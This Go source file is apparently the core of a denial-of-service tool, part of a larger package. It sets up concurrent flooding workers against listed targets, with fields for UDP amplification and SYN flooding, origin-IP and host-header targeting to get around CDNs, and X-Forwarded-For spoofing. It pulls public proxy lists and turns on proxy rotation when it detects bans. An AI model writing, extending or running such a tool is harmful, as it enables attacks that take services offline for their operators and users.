package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"math"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type Job struct {
	Targets    []string
	Mode       string
	Method     string
	Port       int
	Threads    int
	MaxThreads int
	Adaptive   bool
	Duration   time.Duration
	Timeout    time.Duration
	Rate       float64
	MaxMbps    float64
	MaxErrors  uint64
	Hold       time.Duration
	Ramp       int
	ReadLimit  int64
	Paths      []string
	Body       string
	Headers    map[string][]string
	Cookie     string
	Proxies    []string
	Servers    []string
	AutoProxy  bool
	HTTP2      bool
	Insecure   bool
	NoKeep     bool
	XFF        bool
	BanThresh  int
	OriginIP   string
	HostHeader string
}

type stats struct {
	sent, ok, errs, timeouts, bytes, latNs, bans uint64
	codes                                        [6]uint64
}

type proxy struct {
	u        *url.URL
	fails    int32
	downTill atomic.Int64
}

type pool struct {
	mu     sync.Mutex
	list   []*proxy
	idx    int
	active atomic.Bool
}

type proxyKey struct{}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

func (p *pool) pick() *proxy {
	if p == nil || len(p.list) == 0 || !p.active.Load() {
		return nil
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	now := time.Now().UnixNano()
	for i := 0; i < len(p.list); i++ {
		pr := p.list[p.idx%len(p.list)]
		p.idx++
		if pr.downTill.Load() > now {
			continue
		}
		return pr
	}
	return nil
}

func (p *pool) report(pr *proxy, ok bool) {
	if pr == nil {
		return
	}
	if ok {
		atomic.StoreInt32(&pr.fails, 0)
		return
	}
	if atomic.AddInt32(&pr.fails, 1) >= 3 {
		pr.downTill.Store(time.Now().Add(60 * time.Second).UnixNano())
		atomic.StoreInt32(&pr.fails, 0)
	}
}

func (p *pool) alive() int {
	if p == nil {
		return 0
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	n, now := 0, time.Now().UnixNano()
	for _, pr := range p.list {
		if pr.downTill.Load() <= now {
			n++
		}
	}
	return n
}

type limiter struct {
	mu     sync.Mutex
	rate   float64
	burst  float64
	tokens float64
	last   time.Time
}

func newLimiter(perSec float64) *limiter {
	if perSec <= 0 {
		return nil
	}
	b := math.Max(1, perSec/10)
	return &limiter{rate: perSec, burst: b, tokens: b, last: time.Now()}
}

func (l *limiter) waitN(ctx context.Context, cost float64) {
	if l == nil {
		return
	}
	if cost > l.burst {
		l.burst = cost
	}
	for {
		l.mu.Lock()
		now := time.Now()
		l.tokens += now.Sub(l.last).Seconds() * l.rate
		if l.tokens > l.burst {
			l.tokens = l.burst
		}
		l.last = now
		if l.tokens >= cost {
			l.tokens -= cost
			l.mu.Unlock()
			return
		}
		need := time.Duration((cost - l.tokens) / l.rate * float64(time.Second))
		l.mu.Unlock()
		select {
		case <-time.After(need):
		case <-ctx.Done():
			return
		}
	}
}

type dynSem struct {
	mu    sync.Mutex
	cond  *sync.Cond
	cur   int
	limit int
}

func newDynSem(n int) *dynSem {
	d := &dynSem{limit: n}
	d.cond = sync.NewCond(&d.mu)
	return d
}

func (d *dynSem) acquire() {
	d.mu.Lock()
	for d.cur >= d.limit {
		d.cond.Wait()
	}
	d.cur++
	d.mu.Unlock()
}

func (d *dynSem) release() {
	d.mu.Lock()
	d.cur--
	d.cond.Signal()
	d.mu.Unlock()
}

func (d *dynSem) setLimit(n int) {
	if n < 1 {
		n = 1
	}
	d.mu.Lock()
	d.limit = n
	d.cond.Broadcast()
	d.mu.Unlock()
}

func (d *dynSem) get() int {
	d.mu.Lock()
	defer d.mu.Unlock()
	return d.limit
}

type Snapshot struct {
	Running  bool
	Elapsed  time.Duration
	Sent     uint64
	OK       uint64
	Errs     uint64
	Timeouts uint64
	Bans     uint64
	Bytes    uint64
	Codes    [6]uint64
	ProxyOn  bool
	Alive    int
	Limit    int
}

type Runner struct {
	rawUDP  net.PacketConn
	ampDst  net.IP
	ampPort int
	ampMake func(*rand.Rand) []byte
	variant string
	job     Job
	st      stats
	pl      *pool
	ctx     context.Context
	cancel  context.CancelFunc
	wg      sync.WaitGroup
	start   time.Time
	mu      sync.Mutex
	logs    []string
	client  *http.Client
	tr      *http.Transport
	live    atomic.Bool
	sem     *dynSem
	bw      *limiter
	synSock net.PacketConn
	udpConn net.Conn
}

func (r *Runner) Log(f string, a ...any) {
	r.mu.Lock()
	r.logs = append(r.logs, fmt.Sprintf(f, a...))
	if len(r.logs) > 300 {
		r.logs = r.logs[len(r.logs)-300:]
	}
	r.mu.Unlock()
}

func (r *Runner) Logs() []string {
	r.mu.Lock()
	defer r.mu.Unlock()
	out := make([]string, len(r.logs))
	copy(out, r.logs)
	return out
}

func (r *Runner) Snap() Snapshot {
	s := Snapshot{
		Running:  r.live.Load(),
		Elapsed:  time.Since(r.start),
		Sent:     atomic.LoadUint64(&r.st.sent),
		OK:       atomic.LoadUint64(&r.st.ok),
		Errs:     atomic.LoadUint64(&r.st.errs),
		Timeouts: atomic.LoadUint64(&r.st.timeouts),
		Bans:     atomic.LoadUint64(&r.st.bans),
		Bytes:    atomic.LoadUint64(&r.st.bytes),
		Alive:    r.pl.alive(),
		Limit:    r.sem.get(),
	}
	for i := range r.st.codes {
		s.Codes[i] = atomic.LoadUint64(&r.st.codes[i])
	}
	if r.pl != nil {
		s.ProxyOn = r.pl.active.Load()
	}
	return s
}

func (r *Runner) Stop() {
	if r.live.Load() {
		r.cancel()
		r.sem.setLimit(1 << 20)
		r.wg.Wait()
		if r.tr != nil {
			r.tr.CloseIdleConnections()
		}
		if r.synSock != nil {
			r.synSock.Close()
		}
		if r.udpConn != nil {
			r.udpConn.Close()
		}
		r.live.Store(false)
	}
}

func (r *Runner) host() string {
	h := r.target(nil)
	if i := strings.Index(h, "://"); i >= 0 {
		h = h[i+3:]
	}
	if i := strings.IndexAny(h, "/?#"); i >= 0 {
		h = h[:i]
	}
	if i := strings.Index(h, ":"); i >= 0 {
		h = h[:i]
	}
	return h
}

func (r *Runner) addr() string {
	return net.JoinHostPort(r.host(), fmt.Sprint(r.job.Port))
}

func (r *Runner) target(rnd *rand.Rand) string {
	if len(r.job.Targets) == 0 {
		return ""
	}
	if rnd == nil || len(r.job.Targets) == 1 {
		return r.job.Targets[0]
	}
	return r.job.Targets[rnd.Intn(len(r.job.Targets))]
}

func (r *Runner) report(pr *proxy, err error) {
	r.pl.report(pr, err == nil)
	if err == nil {
		return
	}
	if ne, ok := err.(net.Error); ok && ne.Timeout() {
		atomic.AddUint64(&r.st.timeouts, 1)
	} else if r.ctx.Err() == nil {
		atomic.AddUint64(&r.st.errs, 1)
	}
}

func NewRunner(j Job) *Runner {
	if j.Threads < 1 {
		j.Threads = 1
	}
	if j.MaxThreads < j.Threads {
		j.MaxThreads = j.Threads * 4
	}
	if j.Timeout <= 0 {
		j.Timeout = 3 * time.Second
	}
	if j.ReadLimit < 1 {
		j.ReadLimit = 8192
	}
	if j.BanThresh < 1 {
		j.BanThresh = 5
	}
	if j.Hold <= 0 {
		j.Hold = 60 * time.Second
	}
	if j.Method == "" {
		j.Method = "GET"
	}
	ctx, cancel := context.WithCancel(context.Background())
	r := &Runner{
		job: j, pl: &pool{}, ctx: ctx, cancel: cancel, start: time.Now(),
		sem: newDynSem(j.Threads), bw: newLimiter(j.MaxMbps * 125000),
	}

	tr := &http.Transport{
		DialContext:         (&net.Dialer{Timeout: 8 * time.Second, KeepAlive: 30 * time.Second}).DialContext,
		MaxIdleConns:        j.MaxThreads * 2,
		MaxIdleConnsPerHost: j.MaxThreads,
		MaxConnsPerHost:     j.MaxThreads,
		IdleConnTimeout:     30 * time.Second,
		DisableCompression:  true,
		ForceAttemptHTTP2:   j.HTTP2,
		DisableKeepAlives:   j.NoKeep,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: j.Insecure},
		Proxy: func(req *http.Request) (*url.URL, error) {
			if pr, ok := req.Context().Value(proxyKey{}).(*proxy); ok && pr != nil {
				return pr.u, nil
			}
			return nil, nil
		},
	}
	r.tr = tr
	r.client = &http.Client{
		Transport: tr,
		Timeout:   j.Timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	return r
}

func (r *Runner) loadProxies() {
	var raw []string
	raw = append(raw, r.job.Proxies...)
	if r.job.AutoProxy {
		r.Log("fetching public proxy lists...")
		hc := &http.Client{Timeout: 15 * time.Second}
		for _, l := range autoLists {
			resp, err := hc.Get(l.url)
			if err != nil {
				continue
			}
			var buf bytes.Buffer
			io.Copy(&buf, io.LimitReader(resp.Body, 4<<20))
			resp.Body.Close()
			for _, line := range strings.Split(buf.String(), "\n") {
				if t := strings.TrimSpace(line); t != "" {
					raw = append(raw, l.scheme+"://"+t)
				}
			}
		}
	}
	seen := map[string]bool{}
	for _, s := range raw {
		s = strings.TrimSpace(s)
		if s == "" || strings.HasPrefix(s, "#") || seen[s] {
			continue
		}
		seen[s] = true
		if !strings.Contains(s, "://") {
			s = "http://" + s
		}
		if u, err := url.Parse(s); err == nil && u.Host != "" {
			r.pl.list = append(r.pl.list, &proxy{u: u})
		}
	}
	if len(r.pl.list) > 400 {
		r.pl.list = r.pl.list[:400]
	}
	if len(r.pl.list) == 0 {
		return
	}
	r.Log("checking %d proxies...", len(r.pl.list))
	var wg sync.WaitGroup
	sem := make(chan struct{}, 80)
	var mu sync.Mutex
	var good []*proxy
	for _, pr := range r.pl.list {
		wg.Add(1)
		go func(pr *proxy) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			c := &http.Client{Timeout: 6 * time.Second, Transport: &http.Transport{
				Proxy: http.ProxyURL(pr.u), DisableKeepAlives: true,
				TLSClientConfig: &tls.Config{InsecureSkipVerify: r.job.Insecure},
			}}
			if resp, err := c.Get(r.job.Targets[0]); err == nil {
				io.CopyN(io.Discard, resp.Body, 512)
				resp.Body.Close()
				mu.Lock()
				good = append(good, pr)
				mu.Unlock()
			}
		}(pr)
	}
	wg.Wait()
	r.pl.list = good
	r.Log("%d proxies alive", len(good))
}

func (r *Runner) watchBans() {
	t := time.NewTicker(time.Second)
	defer t.Stop()
	var lb, le uint64
	for {
		select {
		case <-r.ctx.Done():
			return
		case <-t.C:
			b := atomic.LoadUint64(&r.st.bans)
			e := atomic.LoadUint64(&r.st.errs)
			if !r.pl.active.Load() && len(r.pl.list) > 0 {
				if b-lb >= uint64(r.job.BanThresh) {
					r.pl.active.Store(true)
					r.tr.CloseIdleConnections()
					r.Log("BAN detected (%d/s) -> proxy rotation ON", b-lb)
				} else if e-le > 500 {
					r.pl.active.Store(true)
					r.tr.CloseIdleConnections()
					r.Log("conn failure spike (%d/s) -> proxy rotation ON", e-le)
				}
			}
			lb, le = b, e
		}
	}
}

func (r *Runner) adapt() {
	t := time.NewTicker(2 * time.Second)
	defer t.Stop()
	var ls, le uint64
	for {
		select {
		case <-r.ctx.Done():
			return
		case <-t.C:
			s := atomic.LoadUint64(&r.st.sent)
			e := atomic.LoadUint64(&r.st.errs)
			delta := s - ls
			lim := r.sem.get()
			if delta > 0 {
				rate := float64(e-le) / float64(delta)
				switch {
				case rate > 0.30 && lim < r.job.MaxThreads:
					r.sem.setLimit(lim * 2)
					r.Log("errors %.0f%% -> workers %d", rate*100, r.sem.get())
				case rate < 0.05 && lim > r.job.Threads:
					r.sem.setLimit(lim / 2)
					r.Log("errors %.0f%% -> workers %d", rate*100, r.sem.get())
				}
			}
			ls, le = s, e
			if r.job.MaxErrors > 0 && e >= r.job.MaxErrors {
				r.Log("error ceiling reached, stopping")
				r.cancel()
				return
			}
		}
	}
}

func (r *Runner) Start() {
	r.live.Store(true)
	r.start = time.Now()
	if len(r.job.Proxies) > 0 || r.job.AutoProxy {
		r.loadProxies()
	}
	go r.watchBans()
	if r.job.Adaptive {
		go r.adapt()
	}
	idx, ok := modeIndex[r.job.Mode]
	if !ok {
		r.Log("unknown mode %q, falling back to http", r.job.Mode)
		idx = modeIndex["http"]
	}
	def := modeList[idx]
	if def.init != nil {
		def.init(r)
	}
	workers := r.job.Threads
	if r.job.Adaptive {
		workers = r.job.MaxThreads
	}
	for i := 0; i < workers; i++ {
		r.wg.Add(1)
		go func(i int) {
			defer r.wg.Done()
			rnd := rand.New(rand.NewSource(time.Now().UnixNano() + int64(i)*7919))
			if r.job.Ramp > 0 {
				select {
				case <-time.After(time.Duration(rnd.Intn(r.job.Ramp*1000)) * time.Millisecond):
				case <-r.ctx.Done():
					return
				}
			}
			for {
				select {
				case <-r.ctx.Done():
					return
				default:
				}
				r.sem.acquire()
				if r.ctx.Err() != nil {
					r.sem.release()
					return
				}
				r.bw.waitN(r.ctx, 1)
				if r.ctx.Err() != nil {
					r.sem.release()
					return
				}
				def.fn(r, rnd)
				r.sem.release()
			}
		}(i)
	}
}
